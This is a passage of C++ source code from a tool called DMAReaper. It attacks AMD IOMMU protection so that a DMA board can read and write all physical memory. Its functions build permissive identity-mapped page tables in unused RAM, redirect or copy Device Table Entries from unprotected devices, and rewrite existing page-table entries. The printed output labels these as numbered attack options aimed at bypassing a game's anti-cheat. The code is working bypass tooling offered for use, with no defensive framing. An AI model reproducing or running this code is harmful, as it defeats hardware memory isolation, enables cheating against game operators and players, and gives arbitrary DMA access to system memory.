    uint64_t highEnd = ramSizeBytes - (1ULL << 30);  // RAM_SIZE - 1GB

    Print("[*] Searching high memory (0x%llX - 0x%llX)...\n", highStart, highEnd);

    for (uint64_t addr = highStart; addr < highEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        // Sample a few pages in this region
        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            // Check if page is all zeros or all 0xFF (likely unused)
            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            Print("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Strategy 2: Try near top of RAM (RAM_SIZE - 512MB to RAM_SIZE - 256MB)
    // This region is often unused physical memory holes
    uint64_t topStart = ramSizeBytes - (512ULL << 20);  // RAM_SIZE - 512MB
    uint64_t topEnd = ramSizeBytes - (256ULL << 20);    // RAM_SIZE - 256MB

    Print("[*] Searching near top of RAM (0x%llX - 0x%llX)...\n", topStart, topEnd);

    for (uint64_t addr = topStart; addr < topEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            Print("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Fallback: Use fixed address at ~12GB (0x300000000)
    // This is typically safe as it's above where most kernel data resides
    // but below where AC page tables are (we saw AC uses ~13.8GB)
    uint64_t fallbackAddr = 0x300000000ULL;  // 12GB

    // If RAM is less than 14GB, use a proportionally lower address
    if (ramSizeBytes < (14ULL << 30)) {
        fallbackAddr = (ramSizeBytes * 3) / 4;  // 75% of RAM
        fallbackAddr &= ~(REGION_SIZE - 1);     // Align to 2MB
    }

    Print("[!] No clearly unused region found, using fallback: 0x%016llX\n", fallbackAddr);
    return fallbackAddr;
}

uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    // Build a 4-level AMD IOMMU page table structure with identity mapping
    // This allows all DMA addresses to map directly to physical addresses
    //
    // AMD IOMMU 4-level paging:
    //   Level 4 (PML4): 512 entries, each covers 512GB
    //   Level 3 (PDPT): 512 entries, each covers 1GB
    //   Level 2 (PD):   512 entries, each covers 2MB
    //   Level 1 (PT):   512 entries, each covers 4KB
    //
    // For 64GB identity mapping, we need:
    //   1 PML4 table (4KB)
    //   1 PDPT table (4KB) - 64 entries for 64GB
    //   64 PD tables (256KB) - each covering 1GB with 2MB large pages
    // Total: ~264KB
    //
    // Using 2MB large pages reduces memory requirements significantly

    Print("[*] Building identity-mapped page tables at 0x%016llX\n", baseAddr);

    const uint64_t PAGE_SIZE = 0x1000;  // 4KB
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB
    const int NUM_GB_TO_MAP = 64;  // Map 64GB (covers most systems)

    // AMD IOMMU PTE format:
    // Bit 0: Present (PR)
    // Bit 1: Reserved
    // Bit 5: Accessed
    // Bit 6: Dirty
    // Bits 8:7: Page size (for large pages)
    // Bits 51:12: Next level address / Physical address
    // Bit 61: IR (IO Read)
    // Bit 62: IW (IO Write)

    // Permission bits: Present=1, IR=1 (read), IW=1 (write)
    const uint64_t PERM_BITS = (1ULL << 0) |    // Present
                               (1ULL << 61) |   // IO Read
                               (1ULL << 62);    // IO Write

    // Large page bit (indicates this is a leaf entry with 2MB page)
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE);

    Print("    PML4 at: 0x%016llX\n", pml4Addr);
    Print("    PDPT at: 0x%016llX\n", pdptAddr);
    Print("    PD tables starting at: 0x%016llX\n", pdBaseAddr);
    Print("    Mapping %d GB of physical memory\n", NUM_GB_TO_MAP);

    // Step 1: Build PML4 (Level 4)
    // Only first entry points to PDPT
    uint8_t pml4[PAGE_SIZE] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;  // Points to PDPT

    if (!WriteBytes(pml4Addr, PAGE_SIZE, pml4)) {
        Print("[-] Failed to write PML4\n");
        return 0;
    }
    Print("[+] PML4 written\n");

    // Step 2: Build PDPT (Level 3)
    // NUM_GB_TO_MAP entries point to PD tables (covers 64GB)
    uint8_t pdpt[PAGE_SIZE] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < NUM_GB_TO_MAP; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE)) | PERM_BITS;
    }

    if (!WriteBytes(pdptAddr, PAGE_SIZE, pdpt)) {
        Print("[-] Failed to write PDPT\n");
        return 0;
    }
    Print("[+] PDPT written (%d entries for %d GB)\n", NUM_GB_TO_MAP, NUM_GB_TO_MAP);

    // Step 3: Build PD tables (Level 2)
    // Each PD has 512 entries, each entry is a 2MB large page
    // NUM_GB_TO_MAP PD tables * 512 entries * 2MB = 64GB
    for (int pdIndex = 0; pdIndex < NUM_GB_TO_MAP; pdIndex++) {
        uint8_t pd[PAGE_SIZE] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;

        for (int i = 0; i < 512; i++) {
            // Physical address for this 2MB page
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;

            // Create large page entry (identity mapping: VA == PA)
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }

        uint64_t pdAddr = pdBaseAddr + (pdIndex * PAGE_SIZE);
        if (!WriteBytes(pdAddr, PAGE_SIZE, pd)) {
            Print("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }

        // Progress indicator every 16GB
        if ((pdIndex + 1) % 16 == 0) {
            Print("[+] PD tables written: %d/%d (%d GB mapped)\n",
                  pdIndex + 1, NUM_GB_TO_MAP, pdIndex + 1);
        }
    }
    Print("[+] %d PD tables written (%d x 2MB large pages = %d GB identity mapping)\n",
          NUM_GB_TO_MAP, NUM_GB_TO_MAP * 512, NUM_GB_TO_MAP);

    Print("[+] Page table construction complete\n");
    Print("    Total size: %llu KB\n", (2 + NUM_GB_TO_MAP) * PAGE_SIZE / 1024);
    Print("    Coverage: 0x0 - 0x%llX (%d GB)\n",
          (uint64_t)NUM_GB_TO_MAP * 0x40000000ULL, NUM_GB_TO_MAP);
    Print("    Mapping: Identity (VA == PA)\n");
    Print("    Permissions: Read + Write\n\n");

    return pml4Addr;  // Return address of PML4 (page table root)
}

bool DMAReaper::AttackRedirectPageTable(uint64_t mmioBase, uint16_t deviceId, uint64_t customTableAddr) {
    Print("\n");
    Print("============================================================\n");
    Print("  AMD IOMMU Attack - Option 3: Redirect Page Tables\n");
    Print("============================================================\n");
    Print("  Target Device ID: %04X\n", deviceId);
    Print("  IOMMU MMIO Base:  0x%016llX\n", mmioBase);
    Print("  Strategy: Point DTE to our own permissive page tables\n");
    Print("============================================================\n\n");

    // Step 1: Get Device Table Base
    Print("[*] Step 1: Getting Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Failed to get Device Table Base\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read current DTE
    Print("[*] Step 2: Reading current Device Table Entry...\n");
    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
        return false;
    }

    bool valid = (dte.qword0 & 0x1) != 0;
    int pagingMode = (dte.qword0 >> 9) & 0x7;
    uint64_t oldPageTableRoot = dte.qword0 & 0x000FFFFFFFFFF000ULL;

    Print("[+] Current DTE:\n");
    Print("    Valid: %s\n", valid ? "YES" : "NO");
    Print("    Paging Mode: %d\n", pagingMode);
    Print("    Page Table Root: 0x%016llX\n\n", oldPageTableRoot);

    // Step 3: Find memory for our page tables or use provided address
    uint64_t newPageTableRoot;
    if (customTableAddr != 0) {
        Print("[*] Step 3: Using provided address for custom page tables...\n");
        newPageTableRoot = customTableAddr;
    } else {
        Print("[*] Step 3: Finding memory for custom page tables...\n");
        uint64_t tableMemory = FindUnusedPhysicalMemory();
        if (tableMemory == 0) {
            Print("[-] Failed to find memory for page tables\n");
            return false;
        }

        // Step 4: Build our identity-mapped page tables
        Print("\n[*] Step 4: Building identity-mapped page tables...\n");
        newPageTableRoot = BuildIdentityPageTables(tableMemory);
        if (newPageTableRoot == 0) {
            Print("[-] Failed to build page tables\n");
            return false;
        }
    }

    // Step 5: Create new DTE pointing to our page tables
    Print("[*] Step 5: Creating new DTE with redirected page table root...\n");

    AMD_DEVICE_TABLE_ENTRY newDte;
    // Keep Valid=1, TV=1, Mode=4 (4-level paging)
    // But change PageTableRoot to our tables
    newDte.qword0 = (dte.qword0 & 0xFFF0000000000FFFULL) |  // Keep flags, clear old root
                    (newPageTableRoot & 0x000FFFFFFFFFF000ULL) | // Set new root
                    0x0000000000000003 |  // Valid=1, TV=1
                    (4ULL << 9);          // Mode=4 (4-level)
    newDte.qword1 = dte.qword1;  // Preserve interrupt settings
    newDte.qword2 = dte.qword2;  // Preserve other settings
    newDte.qword3 = 0;

    Print("[+] New DTE:\n");
    Print("    QWord0: 0x%016llX\n", newDte.qword0);
    Print("    Valid: YES\n");
    Print("    Paging Mode: 4 (4-level)\n");
    Print("    OLD Page Table Root: 0x%016llX\n", oldPageTableRoot);
    Print("    NEW Page Table Root: 0x%016llX\n\n", newPageTableRoot);

    // Step 6: Write new DTE
    Print("[*] Step 6: Writing new DTE to Device Table...\n");
    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        Print("[-] Failed to write new DTE\n");
        return false;
    }
    Print("[+] DTE written successfully\n\n");

    // Step 7: Write multiple times to help with cache
    Print("[*] Step 7: Reinforcing DTE write...\n");
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, deviceId, newDte);
        Sleep(5);
    }
    Print("[+] DTE written 10 additional times\n\n");

    // Step 8: Verify
    Print("[*] Step 8: Verifying DTE change...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    if (ReadDeviceTableEntry(deviceTableBase, deviceId, verifyDte)) {
        uint64_t verifyRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;
        if (verifyRoot == newPageTableRoot) {
            Print("[+] VERIFIED: DTE now points to our page tables!\n");
        } else {
            Print("[!] WARNING: DTE shows different root: 0x%016llX\n", verifyRoot);
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  Attack Complete - Option 3: Page Table Redirect\n");
    Print("============================================================\n");
    Print("  Old Page Table Root: 0x%016llX (Anti-cheat's tables)\n", oldPageTableRoot);
    Print("  New Page Table Root: 0x%016llX (Our permissive tables)\n", newPageTableRoot);
    Print("  \n");
    Print("  Advantages:\n");
    Print("    - Did not modify anti-cheat's page tables\n");
    Print("    - New address may bypass IOTLB cache\n");
    Print("    - Our tables allow full memory access\n");
    Print("============================================================\n");
    Print("\n");

    return true;
}

//-----------------------------------------------------------------------------
// StealDTE - Copy DTE from unprotected device to protected device
//-----------------------------------------------------------------------------
bool DMAReaper::StealDTE(uint64_t mmioBase, uint16_t sourceDeviceId, uint16_t targetDeviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  Attack Option 4: Steal DTE from Unprotected Device\n");
    Print("============================================================\n");
    Print("  MMIO Base: 0x%016llX\n", mmioBase);
    Print("  Source Device ID: 0x%04X (unprotected - to copy FROM)\n", sourceDeviceId);
    Print("  Target Device ID: 0x%04X (protected - your DMA board)\n", targetDeviceId);
    Print("============================================================\n\n");

    // Step 1: Get Device Table Base
    Print("[*] Step 1: Locating Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Failed to get device table base\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read source device DTE (the unprotected one)
    Print("[*] Step 2: Reading Source DTE (0x%04X)...\n", sourceDeviceId);
    AMD_DEVICE_TABLE_ENTRY sourceDte;
    if (!ReadDeviceTableEntry(deviceTableBase, sourceDeviceId, sourceDte)) {
        Print("[-] Failed to read source DTE\n");
        return false;
    }

    uint64_t sourcePageTableRoot = sourceDte.qword0 & 0x000FFFFFFFFFF000ULL;
    int sourcePagingMode = (sourceDte.qword0 >> 9) & 0x7;
    bool sourceValid = (sourceDte.qword0 & 0x1) != 0;
    bool sourceTV = (sourceDte.qword0 & 0x2) != 0;

    Print("[+] Source DTE (0x%04X):\n", sourceDeviceId);
    Print("    QWord0: 0x%016llX\n", sourceDte.qword0);
    Print("    QWord1: 0x%016llX\n", sourceDte.qword1);
    Print("    Valid: %s\n", sourceValid ? "YES" : "NO");
    Print("    Translation Valid: %s\n", sourceTV ? "YES" : "NO");
    Print("    Paging Mode: %d (%s)\n", sourcePagingMode,
          sourcePagingMode == 0 ? "PASSTHROUGH" : "PROTECTED");
    Print("    Page Table Root: 0x%016llX\n\n", sourcePageTableRoot);

    // Step 3: Read target device DTE (your DMA board)
    Print("[*] Step 3: Reading Target DTE (0x%04X)...\n", targetDeviceId);
    AMD_DEVICE_TABLE_ENTRY targetDte;
    if (!ReadDeviceTableEntry(deviceTableBase, targetDeviceId, targetDte)) {
        Print("[-] Failed to read target DTE\n");
        return false;
    }

    uint64_t targetPageTableRoot = targetDte.qword0 & 0x000FFFFFFFFFF000ULL;
    int targetPagingMode = (targetDte.qword0 >> 9) & 0x7;
    bool targetValid = (targetDte.qword0 & 0x1) != 0;
    bool targetTV = (targetDte.qword0 & 0x2) != 0;

    Print("[+] Target DTE (0x%04X) - BEFORE:\n", targetDeviceId);
    Print("    QWord0: 0x%016llX\n", targetDte.qword0);
    Print("    QWord1: 0x%016llX\n", targetDte.qword1);
    Print("    Valid: %s\n", targetValid ? "YES" : "NO");
    Print("    Translation Valid: %s\n", targetTV ? "YES" : "NO");
    Print("    Paging Mode: %d (%s)\n", targetPagingMode,
          targetPagingMode == 0 ? "PASSTHROUGH" : "PROTECTED");
    Print("    Page Table Root: 0x%016llX\n\n", targetPageTableRoot);

    // Step 4: Copy source DTE to target
    Print("[*] Step 4: Copying Source DTE to Target...\n");

    // Create new DTE that is a copy of source
    AMD_DEVICE_TABLE_ENTRY newTargetDte;
    newTargetDte.qword0 = sourceDte.qword0;  // Copy entire qword0 (including page table root, mode, flags)
    newTargetDte.qword1 = sourceDte.qword1;  // Copy qword1
    newTargetDte.qword2 = sourceDte.qword2;  // Copy qword2
    newTargetDte.qword3 = sourceDte.qword3;  // Copy qword3

    Print("[+] New Target DTE (copied from source):\n");
    Print("    QWord0: 0x%016llX\n", newTargetDte.qword0);
    Print("    QWord1: 0x%016llX\n", newTargetDte.qword1);
    Print("    Paging Mode: %d\n", sourcePagingMode);
    Print("    Page Table Root: 0x%016llX\n\n", sourcePageTableRoot);

    // Step 5: Write new DTE to target device
    Print("[*] Step 5: Writing DTE to Target Device (0x%04X)...\n", targetDeviceId);
    if (!WriteDeviceTableEntry(deviceTableBase, targetDeviceId, newTargetDte)) {
        Print("[-] Failed to write DTE\n");
        return false;
    }
    Print("[+] DTE written successfully\n\n");

    // Step 6: Write multiple times to help with cache
    Print("[*] Step 6: Reinforcing DTE write...\n");
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, targetDeviceId, newTargetDte);
        Sleep(5);
    }
    Print("[+] DTE written 10 additional times\n\n");

    // Step 7: Verify
    Print("[*] Step 7: Verifying DTE change...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    if (ReadDeviceTableEntry(deviceTableBase, targetDeviceId, verifyDte)) {
        uint64_t verifyRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;
        int verifyMode = (verifyDte.qword0 >> 9) & 0x7;

        Print("[+] Target DTE (0x%04X) - AFTER:\n", targetDeviceId);
        Print("    QWord0: 0x%016llX\n", verifyDte.qword0);
        Print("    Paging Mode: %d\n", verifyMode);
        Print("    Page Table Root: 0x%016llX\n", verifyRoot);

        if (verifyDte.qword0 == newTargetDte.qword0) {
            Print("[+] VERIFIED: Target DTE matches source DTE!\n");
        } else {
            Print("[!] WARNING: Target DTE differs from expected value\n");
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  Attack Complete - Option 4: DTE Steal\n");
    Print("============================================================\n");
    Print("  Source Device: 0x%04X (Bus %d)\n", sourceDeviceId, (sourceDeviceId >> 8) & 0xFF);
    Print("  Target Device: 0x%04X (Bus %d) - Your DMA board\n", targetDeviceId, (targetDeviceId >> 8) & 0xFF);
    Print("  \n");
    Print("  What happened:\n");
    Print("    - Copied entire DTE from unprotected device\n");
    Print("    - Target now uses same page table root as source\n");
    Print("    - If source is passthrough (Mode 0), target is too\n");
    Print("  \n");
    Print("  Note: IOMMU cache may still block access.\n");
    Print("  Try DMA read now to test if bypass worked.\n");
    Print("============================================================\n");
    Print("\n");

    return true;
}

//-----------------------------------------------------------------------------
// PreemptiveProtect - Set up protection BEFORE game starts
// Creates permissive page tables and configures DTE to use them
//-----------------------------------------------------------------------------
bool DMAReaper::PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  Attack Option 5: Preemptive Protection\n");
    Print("============================================================\n");
    Print("  MMIO Base: 0x%016llX\n", mmioBase);
    Print("  Device ID: 0x%04X (your DMA board)\n", deviceId);
    Print("  \n");
    Print("  Strategy:\n");
    Print("    1. Build permissive page tables (allow ALL memory access)\n");
    Print("    2. Configure DTE with Mode=4 pointing to our tables\n");
    Print("    3. When game starts, anti-cheat sees 'already protected'\n");
    Print("    4. Anti-cheat may skip this device or use our tables\n");
    Print("============================================================\n\n");

    // Step 1: Get Device Table Base
    Print("[*] Step 1: Locating Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        Print("[-] Failed to get Device Table Base\n");
        return false;
    }
    Print("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read current DTE
    Print("[*] Step 2: Reading current DTE for device 0x%04X...\n", deviceId);
    AMD_DEVICE_TABLE_ENTRY currentDte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, currentDte)) {
        Print("[-] Failed to read current DTE\n");
        return false;
    }

    bool currentValid = (currentDte.qword0 & 0x1) != 0;
    int currentMode = (currentDte.qword0 >> 9) & 0x7;
    uint64_t currentRoot = currentDte.qword0 & 0x000FFFFFFFFFF000ULL;

    Print("[+] Current DTE state:\n");
    Print("    QWord0: 0x%016llX\n", currentDte.qword0);
    Print("    Valid: %s\n", currentValid ? "YES" : "NO");
    Print("    Paging Mode: %d (%s)\n", currentMode,
          currentMode == 0 ? "PASSTHROUGH" : "PROTECTED");
    Print("    Page Table Root: 0x%016llX\n\n", currentRoot);

    // Step 3: Find unused memory for our page tables
    Print("[*] Step 3: Finding unused physical memory for page tables...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        Print("[-] Failed to find unused memory\n");
        return false;
    }
    Print("[+] Found unused memory at: 0x%016llX\n\n", tableMemory);

    // Step 4: Build identity-mapped page tables (FULL ACCESS)
    Print("[*] Step 4: Building permissive identity-mapped page tables...\n");
    uint64_t pageTableRoot = BuildIdentityPageTables(tableMemory);
    if (pageTableRoot == 0) {
        Print("[-] Failed to build page tables\n");
        return false;
    }
    Print("[+] Page tables built at: 0x%016llX\n\n", pageTableRoot);

    // Step 5: Create new DTE with Mode=4 pointing to our tables
    Print("[*] Step 5: Creating new DTE with preemptive protection...\n");

    AMD_DEVICE_TABLE_ENTRY newDte;
    // Build qword0:
    //   Bit 0: Valid = 1
    //   Bit 1: TV (Translation Valid) = 1
    //   Bits 8:2: Reserved = 0
    //   Bits 11:9: Mode = 4 (4-level paging)
    //   Bits 51:12: Page Table Root (our permissive tables)
    //   Bits 63:52: Reserved = 0x60 (copy from typical DTE)
    newDte.qword0 = 0x6000000000000000ULL |     // Upper reserved bits (typical value)
                    (pageTableRoot & 0x000FFFFFFFFFF000ULL) |  // Page table root
                    (4ULL << 9) |               // Mode = 4 (4-level paging)
                    0x3;                        // Valid=1, TV=1

    // Copy interrupt settings from current DTE or use typical values
    newDte.qword1 = currentDte.qword1 != 0 ? currentDte.qword1 : 0x0000010000000001ULL;
    newDte.qword2 = currentDte.qword2;
    newDte.qword3 = 0;

    Print("[+] New DTE:\n");
    Print("    QWord0: 0x%016llX\n", newDte.qword0);
    Print("    QWord1: 0x%016llX\n", newDte.qword1);
    Print("    Valid: YES\n");
    Print("    Paging Mode: 4 (4-level - PROTECTED)\n");
    Print("    Page Table Root: 0x%016llX (OUR permissive tables)\n\n", pageTableRoot);

    // Step 6: Write new DTE
    Print("[*] Step 6: Writing new DTE to Device Table...\n");
    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        Print("[-] Failed to write DTE\n");
        return false;
    }
    Print("[+] DTE written successfully\n\n");

    // Step 7: Write multiple times to reinforce
    Print("[*] Step 7: Reinforcing DTE write (10 times)...\n");
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, deviceId, newDte);
        Sleep(5);
    }
    Print("[+] DTE reinforced\n\n");

    // Step 8: Verify
    Print("[*] Step 8: Verifying DTE change...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    if (ReadDeviceTableEntry(deviceTableBase, deviceId, verifyDte)) {
        uint64_t verifyRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;
        int verifyMode = (verifyDte.qword0 >> 9) & 0x7;

        Print("[+] Verification:\n");
        Print("    QWord0: 0x%016llX\n", verifyDte.qword0);
        Print("    Paging Mode: %d\n", verifyMode);
        Print("    Page Table Root: 0x%016llX\n", verifyRoot);

        if (verifyRoot == pageTableRoot && verifyMode == 4) {
            Print("[+] SUCCESS: DTE configured with our permissive tables!\n");
        } else if (verifyDte.qword0 == currentDte.qword0) {
            Print("[!] WARNING: DTE unchanged - write may have been blocked!\n");
            Print("[!] The anti-cheat might already be protecting this memory region.\n");
        } else {
            Print("[!] WARNING: DTE has unexpected values\n");
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  Preemptive Protection Setup Complete\n");
    Print("============================================================\n");
    Print("  Device: 0x%04X\n", deviceId);
    Print("  Page Table Root: 0x%016llX\n", pageTableRoot);
    Print("  Mode: 4 (appears as PROTECTED to anti-cheat)\n");
    Print("  \n");
    Print("  IMPORTANT: Run this BEFORE starting the game!\n");
    Print("  \n");
    Print("  What happens now:\n");
    Print("    - Your DMA board appears 'protected' (Mode=4)\n");
    Print("    - But it uses OUR page tables with FULL access\n");
    Print("    - Anti-cheat may see it's already set up and skip it\n");
    Print("  \n");
    Print("  Next step: Start the game and test DMA access!\n");
    Print("============================================================\n");
    Print("\n");

    return true;
}

bool DMAReaper::ModifyPageTables(uint64_t pageTableRoot, int pagingMode) {
    Print("[*] ModifyPageTables: Starting page table modification...\n");
    Print("    Paging Mode: %d-level\n", pagingMode);
    Print("    Page Table Root: 0x%016llX\n\n", pageTableRoot);

    if (pageTableRoot == 0) {
        Print("[-] Invalid page table root (NULL)\n");
        return false;
    }

    if (pagingMode < 1 || pagingMode > 6) {
        Print("[-] Invalid paging mode: %d\n", pagingMode);
        return false;
    }

    // Calculate number of entries to process per level
    // Each level has 512 entries (9 bits), covering different address ranges
    const int ENTRIES_PER_LEVEL = 512;

    // For efficiency, we'll create identity mapping for first 4GB of physical memory
    // This covers most kernel and device memory regions
    const uint64_t MAX_PHYS_ADDR = 0x100000000ULL; // 4GB

    Print("[*] Creating identity mapping for physical address range: 0x0 - 0x%llX\n", MAX_PHYS_ADDR);
    Print("[*] Processing page table hierarchy...\n\n");

    int entriesProcessed = 0;
    int entriesModified = 0;

    // Walk the page table hierarchy recursively
    if (WalkPageTableLevel(pageTableRoot, pagingMode, 0, 0, &entriesProcessed, &entriesModified)) {
        Print("\n[+] Page table modification complete\n");
        Print("    Total entries processed: %d\n", entriesProcessed);
        Print("    Total entries modified:  %d\n", entriesModified);
        return true;
    } else {
        Print("\n[-] Page table modification failed\n");
        return false;
    }
}

bool DMAReaper::WalkPageTableLevel(uint64_t tableAddr, int maxLevel, int currentLevel, uint64_t virtualBase, int* entriesProcessed, int* entriesModified) {
    const int ENTRIES_PER_TABLE = 512;
    const uint64_t PAGE_SIZE = 0x1000; // 4KB

    // Calculate address range covered by each entry at this level
    int bitsPerLevel = 9;
    int remainingLevels = maxLevel - currentLevel - 1;
    uint64_t entryRange = 1ULL << (12 + (bitsPerLevel * remainingLevels));

    Debug("[*] Level %d/%d: Table at 0x%016llX, Entry range: 0x%llX\n",
          currentLevel + 1, maxLevel, tableAddr, entryRange);

    for (int i = 0; i < ENTRIES_PER_TABLE; i++) {
        uint64_t pteAddr = tableAddr + (i * 8);
        uint64_t currentVirtual = virtualBase + (i * entryRange);

        AMD_PAGE_TABLE_ENTRY pte;
        if (!ReadBytes(pteAddr, sizeof(pte), (uint8_t*)&pte.value)) {
            Debug("[-] Failed to read PTE at 0x%016llX\n", pteAddr);
            continue;
        }

        (*entriesProcessed)++;

        // Check if entry is present
        if (!pte.IsPresent()) {
            // Skip non-present entries
            continue;
        }

        if (currentLevel + 1 == maxLevel) {
            // Leaf level - modify PTE to create identity mapping
            if (CreateIdentityMapping(pteAddr, currentVirtual)) {
                (*entriesModified)++;
            }
        } else {
            // Non-leaf level - recurse to next level
            uint64_t nextLevelAddr = pte.GetPhysicalAddress();
            if (nextLevelAddr != 0) {
                WalkPageTableLevel(nextLevelAddr, maxLevel, currentLevel + 1,
                                  currentVirtual, entriesProcessed, entriesModified);
            }
        }

        // Limit processing to first 4GB for efficiency
        if (currentVirtual >= 0x100000000ULL) {
            break;
        }
    }

    return true;
}

bool DMAReaper::CreateIdentityMapping(uint64_t pteAddr, uint64_t virtualAddr) {
    // ============================================================
    // Identity Mapping: Make VA == PA
    // ============================================================
    // We modify the PTE so that when a device requests 'virtualAddr',
    // the IOMMU translates it to the SAME physical address.
    //
    // Example:
    //   Before: Device requests VA 0x1000 -> IOMMU -> PA 0x50000 (restricted)
    //   After:  Device requests VA 0x1000 -> IOMMU -> PA 0x1000  (identity!)
    //
    // This allows the device to access ANY physical memory by using
    // the physical address as the virtual address in DMA requests.
    // ============================================================

    // Step 1: Read current PTE from target memory
    AMD_PAGE_TABLE_ENTRY pte;
    if (!ReadBytes(pteAddr, sizeof(pte), (uint8_t*)&pte.value)) {
        Debug("[-] CreateIdentityMapping: Failed to read PTE at 0x%016llX\n", pteAddr);
        return false;
    }

    // Store original values for debugging
    uint64_t originalPte = pte.value;
    uint64_t originalPhysAddr = pte.GetPhysicalAddress();

    // The target physical address = virtual address (4KB aligned)
    uint64_t targetPhysAddr = virtualAddr & 0x000FFFFFFFFFF000ULL;

    // Step 2: Check if already identity mapped (VA == PA)
    if (originalPhysAddr == targetPhysAddr) {
        // Already identity mapped, just ensure R/W permissions are set
        if (!pte.IsReadable() || !pte.IsWritable()) {
            pte.SetReadable(true);
            pte.SetWritable(true);

            if (!WriteBytes(pteAddr, sizeof(pte), (const uint8_t*)&pte.value)) {
                Debug("[-] CreateIdentityMapping: Failed to update permissions at 0x%016llX\n", pteAddr);
                return false;
            }

            Debug("[+] Updated permissions: VA 0x%016llX -> PA 0x%016llX\n",
                  virtualAddr, targetPhysAddr);
        }
        return true;
    }

    // Step 3: Create new PTE with identity mapping (VA == PA)
    AMD_PAGE_TABLE_ENTRY newPte;
    newPte.value = 0;

    // THE KEY: Set physical address = virtual address
    newPte.SetPhysicalAddress(targetPhysAddr);

    // Set permission bits for full DMA access (AMD IOMMU specific)
    newPte.SetPresent(true);       // Bit 0: PR (Present)
    newPte.SetReadable(true);      // Bit 61: IR (IO Read Permission)
    newPte.SetWritable(true);      // Bit 62: IW (IO Write Permission)

    // Preserve Force Coherent bit (bit 60) from original if set
    if (originalPte & (1ULL << 60)) {
        newPte.SetForceCoherent(true);
    }

    Debug("[*] Creating identity mapping:\n");
    Debug("    PTE Address:    0x%016llX (where PTE is stored)\n", pteAddr);
    Debug("    Virtual Addr:   0x%016llX (DMA address device uses)\n", virtualAddr);
    Debug("    New Phys Addr:  0x%016llX (= VA, identity mapping!)\n", targetPhysAddr);
    Debug("    Old Phys Addr:  0x%016llX (original mapping)\n", originalPhysAddr);
    Debug("    Original PTE:   0x%016llX\n", originalPte);
    Debug("    New PTE:        0x%016llX\n", newPte.value);

    // Step 4: Write modified PTE back to target memory
    if (!WriteBytes(pteAddr, sizeof(newPte), (const uint8_t*)&newPte.value)) {
        Debug("[-] CreateIdentityMapping: Failed to write PTE at 0x%016llX\n", pteAddr);
        return false;
    }

    Debug("[+] Identity mapping created: VA 0x%016llX -> PA 0x%016llX\n", virtualAddr, targetPhysAddr);
    return true;
}

bool DMAReaper::InvalidateIommuCache(uint64_t mmioBase) {
